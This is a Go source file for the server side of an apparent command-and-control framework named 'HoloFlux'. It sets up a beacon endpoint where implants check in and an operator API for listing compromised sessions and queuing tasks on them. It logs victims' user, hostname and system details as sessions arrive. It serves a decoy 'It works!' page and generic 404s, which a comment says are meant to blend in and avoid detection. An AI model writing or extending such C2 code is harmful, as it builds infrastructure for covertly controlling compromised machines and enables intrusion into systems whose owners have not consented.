package server

import (
	"encoding/hex"
	"fmt"
	"log"
	"net/http"
	"strings"
)

// HoloFluxServer is the C2 teamserver.
// It receives beacon checkins, manages sessions, and exposes a REST API for operators.
type HoloFluxServer struct {
	listenAddr string
	psk        []byte // pre-shared key for agent comms (before ECDH)
	sessions   *SessionManager
	mux        *http.ServeMux
	httpSrv    *http.Server
}

func New(listenAddr string, pskHex string) (*HoloFluxServer, error) {
	psk, err := hex.DecodeString(pskHex)
	if err != nil || len(psk) != 32 {
		return nil, fmt.Errorf("PSK must be 64 hex chars (32 bytes), got %d bytes", len(psk))
	}

	s := &HoloFluxServer{
		listenAddr: listenAddr,
		psk:        psk,
		sessions:   NewSessionManager(),
		mux:        http.NewServeMux(),
	}

	s.routes()
	return s, nil
}

func (s *HoloFluxServer) routes() {
	// Beacon endpoint — implants POST here
	s.mux.HandleFunc("/api/beacon", s.BeaconHandler)

	// Operator REST API — trailing slash for prefix matching
	s.mux.HandleFunc("/api/sessions/", func(w http.ResponseWriter, r *http.Request) {
		if r.URL.Path == "/api/sessions/" {
			s.ListSessions(w, r)
			return
		}
		// Route /api/sessions/{id}/task and /api/sessions/{id}/tasks
		trimmed := strings.TrimPrefix(r.URL.Path, "/api/sessions/")
		parts := strings.Split(trimmed, "/")
		if len(parts) >= 2 {
			switch parts[1] {
			case "task":
				s.QueueTaskHandler(w, r)
			case "tasks":
				s.ListTasksHandler(w, r)
			default:
				http.NotFound(w, r)
			}
			return
		}
		http.NotFound(w, r)
	})

	// Exact /api/sessions (no trailing slash) → list sessions
	s.mux.HandleFunc("/api/sessions", func(w http.ResponseWriter, r *http.Request) {
		s.ListSessions(w, r)
	})

	// Catch-all — return generic 404 to blend in
	s.mux.HandleFunc("/", func(w http.ResponseWriter, r *http.Request) {
		if r.URL.Path == "/" {
			w.Header().Set("Content-Type", "text/html")
			fmt.Fprint(w, "<html><body><h1>It works!</h1></body></html>")
			return
		}
		http.NotFound(w, r)
	})
}

func (s *HoloFluxServer) Start() error {
	log.Printf("[*] HoloFlux server listening on %s", s.listenAddr)
	log.Printf("[*] Beacon endpoint: POST %s/api/beacon", s.listenAddr)
	log.Printf("[*] REST API:        GET  %s/api/sessions", s.listenAddr)

	go s.eventLogger()

	s.httpSrv = &http.Server{Addr: s.listenAddr, Handler: s.mux}
	return s.httpSrv.ListenAndServe()
}

func (s *HoloFluxServer) Shutdown() error {
	if s.httpSrv != nil {
		return s.httpSrv.Close()
	}
	return nil
}

func (s *HoloFluxServer) eventLogger() {
	for e := range s.sessions.Events() {
		switch e.Type {
		case "created":
			info := e.Session.AgentInfo()
			log.Printf("[SESSION] New: %s — %s@%s (%s/%s)",
				e.Session.ID(), info.User, info.Hostname, info.OS, info.Arch)
		}
	}
}

func (s *HoloFluxServer) Sessions() *SessionManager {
	return s.sessions
}
